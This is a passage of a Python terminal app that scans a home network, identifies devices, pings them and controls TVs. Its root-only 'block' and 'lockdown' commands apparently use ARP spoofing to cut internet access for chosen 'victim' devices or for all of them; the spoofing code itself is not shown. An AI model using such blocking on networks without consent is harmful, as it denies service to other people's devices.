    if re.search(r"xbox|playstation|ps[45]|nintendo|switch", blob):
        return "Game console", "name"
    if re.search(r"android|galaxy|pixel|oneplus|redmi", blob):
        return "Android phone / tablet", "name"
    if 3389 in ports or (dev.get("names", {}).get("netbios") and "apple" not in blob):
        return "Windows PC", "Remote Desktop port or NetBIOS name"
    if {445, 548, 5001} & ports:
        return "Computer or NAS", "file-sharing ports"
    if "_pod_" in blob or "eero" in blob:
        return "Mesh Wi-Fi node / smart-home device", "name pattern"
    if "randomized" in dev.get("vendor", ""):
        return "Phone, tablet, laptop or watch (likely)", "uses a private MAC address, which modern phones/laptops do"
    return "Unknown", "no identifying signals"


# --------------------------------------------------------------------------
# Small helpers
# --------------------------------------------------------------------------

# macOS's bundled Python links the narrow (non-UTF-8) ncurses, which mis-measures
# multi-byte characters and corrupts the screen. Everything drawn goes through this.
ASCII_MAP = {"─": "-", "·": "|", "…": "...", "—": "-", "–": "-", "→": "->", "↑↓": "Up/Dn",
             "↑": "Up", "↓": "Dn", "›": ">", "’": "'", "‘": "'", "“": '"', "”": '"', "•": "*"}


def asciify(text):
    if text.isascii():
        return text
    for k, v in ASCII_MAP.items():
        text = text.replace(k, v)
    import unicodedata
    text = unicodedata.normalize("NFKD", text)
    return text.encode("ascii", "replace").decode().replace("??", "?")


def display_name(d):
    return d.get("label") or d.get("hostname") or ""


def common_prefix(words):
    if not words:
        return ""
    lo = [w.lower() for w in words]
    p = os.path.commonprefix(lo)
    return words[0][:len(p)]


def quote(text):
    return f'"{text}"' if re.search(r"\s", text) else text


def split_args(text):
    try:
        return shlex.split(text)
    except ValueError:
        try:
            return shlex.split(text + '"')
        except ValueError:
            return text.split()


def split_first(rest):
    """Split the first (possibly quoted) token off `rest`.
    Returns (token_text_without_quotes, raw_token, has_more_after)."""
    if rest.startswith(('"', "'")):
        q = rest[0]
        end = rest.find(q, 1)
        if end == -1:
            return rest[1:], rest, False
        return rest[1:end], rest[:end + 1], len(rest) > end + 1
    m = re.match(r"(\S*)(\s?)", rest)
    return m.group(1), m.group(1), bool(m.group(2))


# --------------------------------------------------------------------------
# The app
# --------------------------------------------------------------------------

class App:
    def __init__(self, scr):
        self.scr = scr
        self.lock = threading.RLock()
        self.devices = []
        self.network = None
        self.iface = ""
        self.scanning = False
        self.scan_status = ""
        self.last_scan = None
        self.known = None            # mac -> device, from previous scan
        self.labels = load_labels()
        self.events = []             # (time, text, color)
        self.message = None          # (time, text, color)

        self.view = "list"           # list | info | ping | help
        self.sel = 0
        self.top = 0
        self.scroll = 0
        self.filter = ""
        self.sort = "ip"

        self.input = ""
        self.history = []
        self.hist_idx = None
        self.comp = None             # Tab-cycling state

        self.info = {}               # ip -> probe results
        self.info_ip = None
        self._layout = {"mode": "plain"}
        self.ping_ip = None
        self.ping_lines = []
        self.ping_proc = None
        self.session = None
        self.watching = False
        self.watch_interval = 30
        self.running = True

    # ---------------- state helpers ----------------

    def msg(self, text, color="info"):
        self.message = (time.time(), text, color)

    def event(self, text, color="info"):
        self.events.append((time.time(), text, color))
        self.events = self.events[-200:]

    def all_devices(self):
        with self.lock:
            devs = list(self.devices)
        for d in devs:
            d["label"] = self.labels.get(d["mac"])
        return devs

    def visible(self):
        devs = self.all_devices()
        if self.filter:
            f = self.filter.lower()
            devs = [d for d in devs if f in " ".join([
                d["ip"], d["mac"], display_name(d), d.get("hostname") or "", d.get("vendor") or "",
                ", ".join(d.get("notes", [])), self.type_of(d)]).lower()]
        key = {
            "ip": lambda d: ipaddress.IPv4Address(d["ip"]),
            "name": lambda d: (not display_name(d), display_name(d).lower()),
            "vendor": lambda d: (not d.get("vendor"), (d.get("vendor") or "").lower()),
            "mac": lambda d: d["mac"],
        }[self.sort]
        return sorted(devs, key=key)

    def selected(self):
        v = self.visible()
        if not v:
            return None
        self.sel = max(0, min(self.sel, len(v) - 1))
        return v[self.sel]

    def type_of(self, d):
        inf = self.info.get(d["ip"])
        if inf and inf.get("guess"):
            return inf["guess"][0]
        return ""

    def ref(self, d):
        """How to refer to a device in a command."""
        if not d:
            return "<device>"
        name = display_name(d)
        if name:
            same = [x for x in self.devices if display_name(x).lower() == name.lower()]
            if len(same) == 1:
                return quote(name)
        return d["ip"]

    def resolve(self, text):
        """Find a device by label, hostname, IP, MAC or #row. Returns (dev, error)."""
        t = text.strip().strip("\"'").strip()
        devs = self.all_devices()
        if not t:
            d = self.selected() if self.view == "list" else self.current_device()
            return (d, None) if d else (None, "no device given")
        if re.fullmatch(r"#?\d{1,3}", t) and t.lstrip("#").isdigit() and not re.fullmatch(r"\d+\.\d+.*", t):
            v = self.visible()
            n = int(t.lstrip("#"))
            if 1 <= n <= len(v):
                return v[n - 1], None
        tl = t.lower()
        fields = lambda d: [x for x in (d.get("label"), d.get("hostname"), d["ip"], d["mac"]) if x]
        for test in (lambda f: f.lower() == tl,
                     lambda f: f.lower().startswith(tl),
                     lambda f: tl in f.lower()):
            hits = [d for d in devs if any(test(f) for f in fields(d))]
            if len(hits) == 1:
                return hits[0], None
            if len(hits) > 1:
                return None, f"'{t}' matches {len(hits)} devices: " + ", ".join(
                    self.ref(d) for d in hits[:6]) + " — be more specific or use the IP"
        return None, f"no device matches '{t}' — press Tab to autocomplete"

    def resolve_leading(self, args):
        """Resolve a device from the first N args (so quotes are optional).
        Returns (dev, remaining_args, error)."""
        if not args:
            d, err = self.resolve("")
            return d, [], err
        first_err = None
        for n in range(len(args), 0, -1):
            d, err = self.resolve(" ".join(args[:n]))
            if d:
                return d, args[n:], None
            if n == 1:
                first_err = err
        return None, [], first_err

    def current_device(self):
        ip = (self.info_ip if self.view == "info" else self.ping_ip if self.view == "ping"
              else self.session.ip if self.view == "session" and self.session else None)
        if ip:
            return next((d for d in self.devices if d["ip"] == ip), None)
        return self.selected()

    # ---------------- scanning ----------------

    def start_scan(self):
        if self.scanning:
            self.msg("A scan is already running.", "warn")
            return
        self.scanning = True
        threading.Thread(target=self._scan, daemon=True).start()

    def _scan(self):
        def log(text):
            self.scan_status = text

        def progress(network, done, total):
            self.scan_status = f"Pinging {network}: {done}/{total}"

        try:
            network, devices = scan(log=log, progress=progress)
            iface = local_network()[0]
        except SystemExit as e:
            self.msg(str(e), "error")
            return
        except Exception as e:
            self.msg(f"Scan failed: {e}", "error")
            return
        finally:
            self.scanning = False
            self.scan_status = ""

        # Phones don't always answer name queries; keep names learned earlier.
        if self.known:
            for d in devices:
                old = self.known.get(d["mac"])
                if old and not d.get("hostname") and old.get("hostname"):
                    d["hostname"] = old["hostname"]
                    d["names"] = old.get("names", d.get("names"))
        with self.lock:
            prev_sel = self.selected()
            self.network, self.iface, self.devices = network, iface, devices
            self.last_scan = time.time()
            now = {d["mac"]: d for d in devices}
            if self.known is not None:
                for mac, d in now.items():
                    if mac not in self.known:
                        self.event(f"+ joined: {self.ref(d)} ({d['ip']}, {mac})", "good")
                for mac, d in self.known.items():
                    if mac not in now:
                        self.event(f"- left:   {self.ref(d)} ({d['ip']}, {mac})", "warn")
            self.known = now
            if prev_sel:
                v = self.visible()
                for i, d in enumerate(v):
                    if d["mac"] == prev_sel["mac"]:
                        self.sel = i
        named = sum(1 for d in devices if display_name(d))
        self.msg(f"Scan complete: {len(devices)} devices, {named} with names.", "good")

    def _watch_loop(self):
        while self.watching and self.running:
            if not self.scanning:
                self.start_scan()
            end = time.time() + self.watch_interval
            while time.time() < end and self.watching and self.running:
                time.sleep(0.2)

    # ---------------- info ----------------

    def start_info(self, d):
        ip = d["ip"]
        self.info_ip = ip
        self.view = "info"
        self.scroll = 0
        prev = self.info.get(ip) or {}
        inf = {"pending": {"ping", "ports", "mdns", "upnp", "netbios"}, "started": time.time()}
        self.info[ip] = inf

        def empty(v):
            return not v or (isinstance(v, dict) and not any(v.values()))

        def task(key, fn):
            try:
                val = fn()
            except Exception as e:
                val = None
                inf.setdefault("errors", []).append(f"{key}: {e}")
            if empty(val) and not empty(prev.get(key)):
                val = prev[key]   # device was slow this time; keep what we learned before
                inf.setdefault("stale", set()).add(key)
            inf[key] = val
            inf["pending"].discard(key)
            if key == "ports" and "ports" in inf.get("stale", set()):
                inf["web"] = prev.get("web")
            elif key == "ports" and inf.get("ports"):
                web = [p for p in WEB_PORTS if p in inf["ports"]]
                if web:
                    inf["pending"].add("web")
                    inf["web"] = [r for r in (probe_http(ip, p) for p in web) if r]
                    inf["pending"].discard("web")
            inf["guess"] = guess_type(d, inf)

        jobs = [("ping", lambda: probe_ping(ip)),
                ("ports", lambda: probe_ports(ip)),
                ("mdns", lambda: probe_mdns(ip)),
                ("upnp", lambda: probe_upnp(ip)),
                ("netbios", lambda: netbios_names([ip]).get(ip))]
        if d.get("is_self"):
            jobs = [j for j in jobs if j[0] not in ("mdns",)]
            inf["pending"].discard("mdns")
        for key, fn in jobs:
            threading.Thread(target=task, args=(key, fn), daemon=True).start()
        inf["guess"] = guess_type(d, inf)

    # ---------------- ping ----------------

    def start_ping(self, d):
        self.stop_ping()
        self.ping_ip = d["ip"]
        self.ping_lines = [f"PING {self.ref(d)} ({d['ip']}) — Esc to stop"]
        self.view = "ping"
        try:
            self.ping_proc = subprocess.Popen(["ping", d["ip"]], stdout=subprocess.PIPE,
                                              stderr=subprocess.STDOUT, text=True, bufsize=1)
        except OSError as e:
            self.ping_lines.append(f"failed: {e}")
            return
        proc = self.ping_proc

        def reader():
            for line in proc.stdout:
                self.ping_lines.append(line.rstrip())
                self.ping_lines = self.ping_lines[-1000:]
        threading.Thread(target=reader, daemon=True).start()

    def stop_ping(self):
        if self.ping_proc and self.ping_proc.poll() is None:
            self.ping_proc.terminate()
        self.ping_proc = None

    def ping_stats(self):
        times = [float(m.group(1)) for l in self.ping_lines
                 for m in [re.search(r"time[=<]([\d.]+)", l)] if m]
        seqs = [int(m.group(1)) for l in self.ping_lines
                for m in [re.search(r"icmp_seq[=](\d+)", l)] if m]
        timeouts = sum(1 for l in self.ping_lines if "timeout" in l.lower())
        sent = (max(seqs) + 1) if seqs else timeouts
        sent = max(sent, len(times) + timeouts)
        if not sent:
            return "waiting for replies…"
        loss = 100 * (sent - len(times)) / sent
        s = f"{len(times)}/{sent} replies, {loss:.0f}% loss"
        if times:
            s += f", last {times[-1]:.1f} ms, avg {sum(times) / len(times):.1f} ms, max {max(times):.1f} ms"
        return s

    # ---------------- commands ----------------

    def execute(self, line):
        line = line.strip()
        if not line:
            return
        self.message = None
        self.history.append(line)
        args = split_args(line)
        if not args:
            return
        cmd = ALIASES.get(args[0].lower(), args[0].lower())
        args = args[1:]
        handler = getattr(self, f"cmd_{cmd}", None)
        if not handler:
            close = [c for c in COMMANDS if c.startswith(cmd[:2])]
            self.msg(f"Unknown command '{cmd}'." + (f" Did you mean: {', '.join(close)}?" if close else
                                                    " Type help for the list."), "error")
            return
        handler(args)

    def cmd_scan(self, args):
        self.view = "list"
        self.start_scan()
        self.msg("Scanning…")

    def cmd_info(self, args):
        d, _, err = self.resolve_leading(args)
        if not d:
            return self.msg(err, "error")
        self.start_info(d)
        self.msg(f"Probing {self.ref(d)}: ping, ports, Bonjour, UPnP, NetBIOS…")

    def cmd_label(self, args):
        if len(args) < 2:
            return self.msg('Usage: label <device> "name"   e.g. label 192.168.1.20 "Living room TV"', "warn")
        d, rest, err = self.resolve_leading(args[:-1])
        if not d:
            return self.msg(err, "error")
        name = " ".join(rest + [args[-1]]).strip()
        self.labels[d["mac"]] = name
        self._save_labels()
        self.msg(f"Labelled {d['mac']} ({d['ip']}) as \"{name}\". Labels follow the MAC across rescans.", "good")

    def cmd_unlabel(self, args):
        d, _, err = self.resolve_leading(args)
        if not d:
            return self.msg(err, "error")
        if self.labels.pop(d["mac"], None) is None:
            return self.msg(f"{self.ref(d)} has no label.", "warn")
        self._save_labels()
        self.msg(f"Removed label from {d['ip']}.", "good")

    def _save_labels(self):
        os.makedirs(CONFIG_DIR, exist_ok=True)
        with open(LABELS_FILE, "w") as f:
            json.dump(self.labels, f, indent=2, sort_keys=True)

    def cmd_ping(self, args):
        d, _, err = self.resolve_leading(args)
        if not d:
            return self.msg(err, "error")
        self.start_ping(d)

    def cmd_remote(self, args):
        d, _, err = self.resolve_leading(args)
        if not d:
            return self.msg(err, "error")
        known = (self.info.get(d["ip"]) or {}).get("ports")
        if known is None:
            self.msg(f"Looking for a TV remote on {self.ref(d)}...")
            threading.Thread(target=self._open_remote, args=(d,), daemon=True).start()
        else:
            self._open_remote(d, known)

    def _open_remote(self, d, found=None):
        if found is None:
            found = probe_ports(d["ip"])
            self.info.setdefault(d["ip"], {"pending": set()})["ports"] = found
        port = next((p for p in found if p in REMOTE_PORTS), None)
        if not port:
            return self.msg(f"{self.ref(d)} is not a TV with a remote (need Android/Google TV or Roku).", "warn")
        self.start_session(make_remote(self, d, port))
        self.msg("TV remote: press keys to control the TV. Esc closes it.", "good")

    def cmd_block(self, args):
        d, _, err = self.resolve_leading(args)
        if not d:
            return self.msg(err, "error")
        if d.get("is_self"):
            return self.msg("That's this computer — blocking yourself would be heroic.", "warn")
        if d.get("is_router"):
            return self.msg("That's the router itself; everything would go dark.", "warn")
        if not d.get("mac"):
            return self.msg(f"{self.ref(d)} has no MAC address yet — rescan first.", "warn")
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return self.msg("Blocking needs raw packets — restart with: sudo python3 netfuk.py", "error")
        self.start_session(BlockSession(self, d))
        self.msg(f"Blocking {self.ref(d)} — it should lose internet within ~10s. Esc to unblock.", "good")

    def cmd_unblock(self, args):
        if isinstance(self.session, BlockAllSession):
            return self.cmd_release(args)
        if isinstance(self.session, BlockSession):
            self.close_session()
            self.view = "list"
            self.msg("Unblocked — truthful ARPs sent; the device recovers in seconds.", "good")
        else:
            self.msg("Nothing is being blocked right now.", "warn")

    def cmd_lockdown(self, args):
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return self.msg("Lockdown needs raw packets — restart with: sudo python3 netfuk.py", "error")
        others = [d for d in self.all_devices()
                  if not d.get("is_self") and not d.get("is_router")]
        victims = [d for d in others if d.get("mac")]
        if not victims:
            if others:
                return self.msg("Other devices are present but none have a MAC yet — rescan first.", "warn")
            return self.msg("No other devices found to block — scan first.", "warn")
        skipped = len(others) - len(victims)
        capped = max(0, len(victims) - LOCKDOWN_MAX)
        if capped:
            victims = victims[:LOCKDOWN_MAX]
        self.start_session(BlockAllSession(self, victims))
        notes = []
        if skipped:
            notes.append(f"{skipped} without a MAC skipped — rescan to include them")
        if capped:
            notes.append(f"{capped} over the {LOCKDOWN_MAX}-device cap left online")
        extra = f" ({'; '.join(notes)})" if notes else ""
        self.msg(f"Locking down {len(victims)} device(s){extra}. Only this computer and the "
                 f"router keep internet — Esc or 'release' reconnects them all.", "good")

    def cmd_release(self, args):
        if isinstance(self.session, BlockAllSession):
            self.close_session()
            self.view = "list"
            self.msg("Lockdown released — truthful ARPs sent; devices recover in seconds.", "good")
        else:
            self.msg("No lockdown is active right now.", "warn")

    def start_session(self, sess):
        self.close_session()
        self.stop_ping()
        self.session = sess
        self.view = "session"
        self.scroll = 0
        sess.start()

    def close_session(self):
        if self.session:
            self.session.close()
            self.session = None

    def cmd_open(self, args):
        port = None
        if args and args[-1].isdigit() and len(args) > 1:
            port = int(args[-1])
            args = args[:-1]
        d, _, err = self.resolve_leading(args)
        if not d:
            return self.msg(err, "error")
        if port is None:
            inf = self.info.get(d["ip"], {})
            web = [p for p in WEB_PORTS if p in (inf.get("ports") or [])]
            if inf.get("ports") is not None and not web:
                return self.msg(f"No web ports found on {self.ref(d)}. Try: open {self.ref(d)} <port>", "warn")
            port = web[0] if web else 80
        scheme = "https" if port in (443, 8443, 5001) else "http"
        url = f"{scheme}://{d['ip']}" + ("" if port in (80, 443) else f":{port}")
        opener = "open" if IS_MAC else "xdg-open"
        subprocess.Popen([opener, url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.msg(f"Opening {url} in your browser…", "good")

    def cmd_copy(self, args):
        what = "ip"
        if args and args[-1].lower() in ("ip", "mac", "name"):
            what = args[-1].lower()
            args = args[:-1]
        d, _, err = self.resolve_leading(args)
        if not d:
            return self.msg(err, "error")
        value = {"ip": d["ip"], "mac": d["mac"], "name": display_name(d) or d["ip"]}[what]
        cmd = ["pbcopy"] if IS_MAC else ["xclip", "-selection", "clipboard"]
        try:
            subprocess.run(cmd, input=value, text=True, timeout=3)
            self.msg(f"Copied {what.upper()} {value} to the clipboard.", "good")
        except Exception as e:
            self.msg(f"Couldn't copy: {e}", "error")

    def cmd_filter(self, args):
        self.filter = " ".join(args)
        self.view = "list"
        self.sel = 0
        n = len(self.visible())
        self.msg(f"Filter '{self.filter}': {n} matching devices. Type 'filter' alone to clear."
                 if self.filter else "Filter cleared.")

    def cmd_sort(self, args):
        if not args or args[0].lower() not in SORT_FIELDS:
            return self.msg("Usage: sort " + "|".join(SORT_FIELDS), "warn")
        self.sort = args[0].lower()
        self.view = "list"
        self.msg(f"Sorted by {self.sort}.")

    def cmd_watch(self, args):
        if args and args[0].lower() in ("off", "stop"):
            self.watching = False
            return self.msg("Watch mode off.")
        if args and args[0].isdigit():
            self.watch_interval = max(10, int(args[0]))
        elif self.watching and not args:
            self.watching = False
            return self.msg("Watch mode off.")
        if not self.watching:
            self.watching = True
            threading.Thread(target=self._watch_loop, daemon=True).start()
        self.msg(f"Watching: rescanning every {self.watch_interval}s. Joins/leaves appear below. "
                 "('watch off' to stop. Departures can lag up to ~20 min while the ARP entry expires.)", "good")

    def cmd_export(self, args):
        devs = self.visible()
        if not devs:
            return self.msg("Nothing to export yet — run scan first.", "warn")
        path = os.path.expanduser(args[0]) if args else os.path.expanduser(
            time.strftime("~/netscan-%Y%m%d-%H%M%S.csv"))
        rows = [{"ip": d["ip"], "mac": d["mac"], "label": d.get("label") or "",
                 "hostname": d.get("hostname") or "", "vendor": d.get("vendor") or "",
                 "type": self.type_of(d), "notes": ", ".join(d.get("notes", []))} for d in devs]
        try:
            if path.lower().endswith(".json"):
                with open(path, "w") as f:
                    json.dump(rows, f, indent=2)
            else:
                with open(path, "w", newline="") as f:
                    w = csv.DictWriter(f, fieldnames=list(rows[0]))
                    w.writeheader()
                    w.writerows(rows)
        except OSError as e:
            return self.msg(f"Export failed: {e}", "error")
        self.msg(f"Exported {len(rows)} devices to {path}", "good")

    def cmd_help(self, args):
        self.view = "help"
        self.scroll = 0

    def cmd_quit(self, args):
        self.running = False

    # ---------------- tab completion ----------------

    def device_candidates(self, partial=""):
        """Names when typing letters, IPs/MACs when typing digits."""
        out = []
        numeric = partial[:1].isdigit()
        for d in self.visible():
            if numeric:
                cands = (d["ip"], d["mac"])
            elif partial:
                cands = (d.get("label"), d.get("hostname"), d["mac"])
            else:
                cands = (display_name(d) or d["ip"],)
            for c in cands:
                if c and c not in out:
                    out.append(c)
        return out

    def completions(self, buf):
        """Return (prefix, partial, matches, quote_style) for the token being typed."""
        if not re.search(r"\s", buf.lstrip()):
            word = buf.strip().lower()
            return buf[:len(buf) - len(buf.lstrip())], word, [c for c in COMMANDS if c.startswith(word)], "cmd"
        m = re.match(r"^(\s*\S+\s+)(.*)$", buf, re.S)
        head, rest = m.group(1), m.group(2)
        cmd = ALIASES.get(head.strip().lower(), head.strip().lower())
        if cmd in DEVICE_CMDS:
            tok, raw, more = split_first(rest)
            if not more:
                # In a device profile with no argument typed yet, Tab fills in
                # the device you're viewing rather than cycling through all of them.
                if not tok and self.view in ("info", "ping", "session"):
                    d = self.current_device()
                    if d:
                        return head, tok, [d["ip"]], "dev"
                cands = self.device_candidates(tok)
                tl = tok.lower()
                hits = [c for c in cands if c.lower().startswith(tl)]
                if not hits and tl:
                    hits = [c for c in cands if tl in c.lower()]
                return head, tok, hits, "dev"
            after = rest[len(raw):].lstrip()
            prefix = buf[:len(buf) - len(after)]
            if cmd == "copy":
                return prefix, after, [c for c in ("ip", "mac", "name") if c.startswith(after.lower())], "word"
            if cmd == "label" and not after:
                d, _ = self.resolve(tok)
                if d and d.get("hostname"):
                    return prefix, after, [d["hostname"]], "dev"
            return prefix, after, [], "word"
        if cmd == "sort":
            return head, rest, [f for f in SORT_FIELDS if f.startswith(rest.lower())], "word"
        if cmd == "watch":
            return head, rest, [w for w in ("off", "30", "60") if w.startswith(rest.lower())], "word"
        return head, rest, [], "word"

    def tab(self):
        if self.comp and self.input == self.comp["result"]:
            c = self.comp
            c["idx"] = (c["idx"] + 1) % len(c["matches"])
            self.input = c["result"] = c["prefix"] + c["render"](c["matches"][c["idx"]])
            return
        self.comp = None
        prefix, partial, matches, style = self.completions(self.input)
        if not matches:
            self.msg("No completions." if self.devices or style == "cmd" else
                     "No devices yet — wait for the scan to finish.", "warn")
            return
        render = (lambda c: quote(c) + " ") if style == "dev" else (lambda c: c + " ")
        if len(matches) == 1:
            self.input = prefix + render(matches[0])
            return
        cp = common_prefix(matches)
        if len(cp) > len(partial):
            self.input = prefix + ('"' + cp if re.search(r"\s", cp) and style == "dev" else cp)
        else:
            self.input = prefix + render(matches[0])
            self.comp = {"prefix": prefix, "matches": matches, "idx": 0,
                         "render": render, "result": self.input}
        self.msg("Matches: " + ", ".join(matches[:12]) + (" …" if len(matches) > 12 else "")
                 + "   (Tab again to cycle)")

    # ---------------- input ----------------

    def handle_key(self, k):
        if k != "\t":
            self.comp = None
        sess = self.session if self.view == "session" else None
        if sess:
            if k == "\x1b":
                if self.input:
                    self.input = ""
                else:
                    back = "info" if self.info_ip == sess.ip and sess.ip in self.info else "list"
                    self.close_session()
                    self.view = back
                    self.msg("Session closed.")
                return
            if sess.mode == "keys" and not self.input:
                if k == ":":
                    self.input = ":"
                    return
                if sess.on_key(k):
                    return
            if k in ("\n", "\r", curses.KEY_ENTER):
                line, self.input = self.input, ""
                if line.startswith((":", "/")):          # an app command typed inside a session
                    if line[1:].strip():
                        self.execute(line[1:])
                        if self.view != "session" and self.session is sess:
                            self.close_session()     # the command moved us elsewhere
                elif sess.mode == "line":
                    sess.on_line(line)
                return
            if k in (curses.KEY_UP, curses.KEY_DOWN, curses.KEY_PPAGE, curses.KEY_NPAGE) and sess.mode == "line":
                page = max(1, self.main_height() - 2)
                step = {curses.KEY_UP: 1, curses.KEY_DOWN: -1, curses.KEY_PPAGE: page, curses.KEY_NPAGE: -page}[k]
                self.scroll = max(0, self.scroll + step)     # scroll the log back
                return
        if k in ("\n", "\r", curses.KEY_ENTER):
            line, self.input = self.input, ""
            self.hist_idx = None
            if line.strip():
                self.execute(line)
            elif self.view == "list":
                d = self.selected()
                if d:
                    self.input = ""
                    self.cmd_info([d["ip"]])
            elif self.view == "help":
                self.view = "list"
            return
        if k == "\t":
            return self.tab()
        if k == "\x1b":
            if self.input:
                self.input = ""
            elif self.view != "list":
                self.stop_ping()
                self.view = "list"
            elif self.filter:
                self.cmd_filter([])
            return
        if k in (curses.KEY_BACKSPACE, "\x7f", "\b", "\x08"):
            self.input = self.input[:-1]
            return
        if k == "\x15":  # Ctrl-U
            self.input = ""
            return
        if k == "\x17":  # Ctrl-W: delete word
            self.input = re.sub(r"\S*\s*$", "", self.input.rstrip()) if self.input.strip() else ""
            return
        if k in ("\x10", "\x0e"):  # Ctrl-P / Ctrl-N: history
            if not self.history:
                return
            if self.hist_idx is None:
                self.hist_idx = len(self.history)
            self.hist_idx += -1 if k == "\x10" else 1
            self.hist_idx = max(0, min(self.hist_idx, len(self.history)))
            self.input = self.history[self.hist_idx] if self.hist_idx < len(self.history) else ""
            return
        if k in (curses.KEY_UP, curses.KEY_DOWN, curses.KEY_PPAGE, curses.KEY_NPAGE,
                 curses.KEY_HOME, curses.KEY_END):
            page = max(1, self.main_height() - 2)
            step = {curses.KEY_UP: -1, curses.KEY_DOWN: 1, curses.KEY_PPAGE: -page,
                    curses.KEY_NPAGE: page, curses.KEY_HOME: -10 ** 6, curses.KEY_END: 10 ** 6}[k]
            if self.view == "list":
                self.sel = max(0, min(self.sel + step, len(self.visible()) - 1))
            else:
                self.scroll = max(0, self.scroll + step)
            return
        if isinstance(k, str) and k.isprintable():
            self.input += k

    # ---------------- drawing ----------------

    # ---------------- layout ----------------
    #  side:  [logo + summary | results]   (wide windows)
    #  stack: [logo | summary] over [results]
    #  plain: title bar over [results]     (small windows)
    #  The separator, message, hints and input bar always sit at the bottom.

    FOOTER = 5

    def layout(self):
        h, w = self.scr.getmaxyx()
        main_h = h - self.FOOTER
        arts = (LOGO, LOGO_SMALL) if UNICODE_OK else (LOGO_SMALL,)
        for art in arts:
            aw = max(map(len, art))
            lw = aw + 2                                   # left panel width
            if w >= lw + 1 + 72 and main_h >= len(art) + 8:
                return {"mode": "side", "art": art, "lw": lw, "x": lw + 2, "top": 0,
                        "height": main_h, "width": w - lw - 2}
        for art in arts:
            if w >= max(map(len, art)) + 2 and main_h >= len(art) + 1 + 10:
                return {"mode": "stack", "art": art, "x": 0, "top": len(art) + 1,
                        "height": main_h - len(art) - 1, "width": w}
        return {"mode": "plain", "art": None, "x": 0, "top": 1, "height": main_h - 1, "width": w}

    def main_height(self):
        return max(1, self.layout()["height"] - 1)

    def draw_logo(self, y, x, art):
        for i, line in enumerate(art):
            self.put(y + i, x, line, self.color("logo"), raw=True)

    def summary(self):
        """(label, value, color) rows describing the current scan."""
        devs = self.all_devices()
        rows = []
        if self.network:
            rows.append(("Network", f"{self.network} ({self.iface})", "info"))
            named = sum(1 for d in devs if display_name(d))
            labelled = sum(1 for d in devs if d.get("label"))
            rows.append(("Devices", f"{len(devs)}  ({named} named, {labelled} labelled)", "good"))
            gw = next((d["ip"] for d in devs if d.get("is_router")), None)
            me = next((d["ip"] for d in devs if d.get("is_self")), None)
            if gw:
                rows.append(("Router", gw, "info"))
            if me:
                rows.append(("You", me, "self"))
        if self.scanning:
            rows.append(("Status", self.scan_status or "scanning...", "warn"))
        elif self.watching:
            rows.append(("Status", f"watching, every {self.watch_interval}s", "good"))
        else:
            rows.append(("Status", "idle" if self.devices else "starting...", "dim"))
        if self.last_scan:
            rows.append(("Last scan", time.strftime("%H:%M:%S", time.localtime(self.last_scan)), "info"))
        if self.filter:
            rows.append(("Filter", f"'{self.filter}' ({len(self.visible())} shown)", "warn"))
        if self.sort != "ip":
            rows.append(("Sort", self.sort, "info"))
        return rows

    def draw_summary_rows(self, y, x, width, rows, max_rows):
        for i, (label, value, kind) in enumerate(rows[:max_rows]):
            self.put(y + i, x, label.ljust(10), self.color("dim"))
            v = asciify(value)
            self.put(y + i, x + 10, v if len(v) <= width - 10 else v[: width - 13] + "...", self.color(kind))

    def draw_side_panel(self, lay, bottom):
        art, lw = lay["art"], lay["lw"]
        self.draw_logo(0, 1, art)
        y, width = len(art) + 1, lw - 2
        rows = self.summary()
        self.draw_summary_rows(y, 1, width, rows, bottom - y)
        y += len(rows) + 1
        d = self.selected() if self.view == "list" else self.current_device()
        if d and y + 2 < bottom:
            self.put(y, 1, "SELECTED" if self.view == "list" else "VIEWING", self.color("head"))
            y += 1
            sel = [("Name", display_name(d) or "-", "info"), ("IP", d["ip"], "info"),
                   ("MAC", d["mac"], "info"), ("Vendor", d.get("vendor") or "-", "info")]
            if self.type_of(d):
                sel.append(("Type", self.type_of(d), "good"))
            self.draw_summary_rows(y, 1, width, sel, bottom - y)
            y += len(sel) + 1
        if self.events and y + 2 < bottom:
            self.put(y, 1, "RECENT", self.color("head"))
            y += 1
            for t, text, kind in self.events[-(bottom - y):][::-1]:
                line = time.strftime("%H:%M ", time.localtime(t)) + asciify(text)
                self.put(y, 1, line[:width], self.color(kind))
                y += 1
        for r in range(0, bottom):
            self.put(r, lw, "|", self.color("dim"))

    ox = 0   # x offset of the panel currently being drawn

    def put(self, y, x, text, attr=0, raw=False):
        x += self.ox
        h, w = self.scr.getmaxyx()
        if y < 0 or y >= h or x >= w:
            return
        text = (text if raw and UNICODE_OK else asciify(text))[: max(0, w - x - (1 if y == h - 1 else 0))]
        try:
            self.scr.addstr(y, x, text, attr)
        except curses.error:
            pass

    def color(self, name):
        return {"info": curses.color_pair(0), "good": curses.color_pair(4),
                "warn": curses.color_pair(3), "error": curses.color_pair(6) | curses.A_BOLD,
                "dim": curses.A_DIM, "head": curses.color_pair(1) | curses.A_BOLD,
                "cmd": curses.color_pair(7) | curses.A_BOLD, "self": curses.color_pair(5),
                "title": curses.color_pair(2) | curses.A_BOLD,
                "logo": curses.color_pair(8)}[name]

    def draw(self):
        self.scr.erase()
        h, w = self.scr.getmaxyx()
        if h < 10 or w < 50:
            self.put(0, 0, "Terminal too small — make the window bigger.")
            self.scr.refresh()
            return

        lay = self._layout = self.layout()
        main_bottom = h - self.FOOTER
        if lay["mode"] == "side":
            self.draw_side_panel(lay, main_bottom)
        elif lay["mode"] == "stack":
            art = lay["art"]
            self.draw_logo(0, 1, art)
            sx = max(map(len, art)) + 4
            if w - sx >= 30:
                self.draw_summary_rows(0, sx, w - sx - 1, self.summary(), len(art))
        else:
            rows = self.summary()
            bar = " netfuk  |  " + "  |  ".join(f"{k.lower()}: {v}" for k, v, _ in rows)
            self.put(0, 0, asciify(bar)[:w].ljust(w), self.color("title"))

        self.ox = lay["x"]
        try:
            {"list": self.draw_list, "info": self.draw_info,
             "ping": self.draw_ping, "help": self.draw_help,
             "session": self.draw_session}[self.view](lay["top"], lay["height"], lay["width"])
        finally:
            self.ox = 0

        # message / event line
        line, col = "", "dim"
        if self.message and time.time() - self.message[0] < 10:
            line, col = self.message[1], self.message[2]
        elif self.events:
            t, text, col = self.events[-1]
            line = time.strftime("%H:%M ", time.localtime(t)) + text
        self.put(h - 5, 0, "-" * w, self.color("dim"))
        self.put(h - 4, 1, line, self.color(col))

        # hints
        h1, h2 = self.hints()
        self.draw_hint(h - 3, h1)
        self.draw_hint(h - 2, h2)

        # prompt
        prompt = "› "
